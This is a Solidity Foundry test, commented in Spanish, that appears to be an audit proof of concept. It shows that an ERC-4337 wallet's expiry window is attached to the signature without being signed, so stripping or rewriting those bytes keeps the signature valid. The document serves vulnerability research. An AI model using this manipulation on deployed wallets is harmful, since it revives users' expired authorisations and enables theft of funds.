// SPDX-License-Identifier: MIT
pragma solidity 0.8.29;

import { Test } from "forge-std/src/Test.sol";
import { AtomWallet } from "src/protocol/wallet/AtomWallet.sol";
import { PackedUserOperation } from "@account-abstraction/interfaces/PackedUserOperation.sol";
import { ERC1967Proxy } from "@openzeppelin/contracts/proxy/ERC1967/ERC1967Proxy.sol";

contract MockMultiVault { address public warden; constructor(address w) { warden = w; } function getAtomWarden() external view returns (address) { return warden; } }

/// Hallazgo candidato: la ventana de tiempo (validUntil/validAfter) va pegada a la firma pero NO está firmada
/// (userOpHash de ERC-4337 no incluye userOp.signature). Cualquiera que vea la operación puede quitarle
/// la caducidad (dejar 65 bytes) o cambiarla, y la firma sigue siendo válida.
contract AtomWalletWindowPoC is Test {
    function test_caducidad_se_puede_quitar() public {
        (address owner, uint256 pk) = makeAddrAndKey("owner");
        address entryPoint = address(0xE47);
        MockMultiVault mv = new MockMultiVault(owner);
        AtomWallet impl = new AtomWallet();
        AtomWallet w = AtomWallet(payable(address(new ERC1967Proxy(address(impl), abi.encodeCall(AtomWallet.initialize, (entryPoint, address(mv), bytes32(uint256(1))))))));

        PackedUserOperation memory op;
        op.sender = address(w);
        bytes32 userOpHash = keccak256("op");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", userOpHash)));

        // El dueño firma con caducidad en 1 hora
        uint48 validUntil = uint48(block.timestamp + 1 hours);
        op.signature = abi.encodePacked(r, s, v, validUntil, uint48(0));
        vm.prank(entryPoint);
        uint256 conVentana = w.validateUserOp(op, userOpHash, 0);
        assertEq(uint48(conVentana >> 160), validUntil, "la firma original caduca");

        // Un tercero quita los 12 bytes finales: la misma firma ahora no caduca nunca
        op.signature = abi.encodePacked(r, s, v);
        vm.prank(entryPoint);
        uint256 sinVentana = w.validateUserOp(op, userOpHash, 0);
        assertEq(sinVentana, 0, "valida sin caducidad");

        // O la reescribe a lo que quiera
        op.signature = abi.encodePacked(r, s, v, type(uint48).max, uint48(0));
        vm.prank(entryPoint);
        uint256 otra = w.validateUserOp(op, userOpHash, 0);
        assertEq(uint48(otra >> 160), type(uint48).max, "caducidad reescrita");
        assertEq(uint160(otra), 0, "firma sigue valida");
    }
}
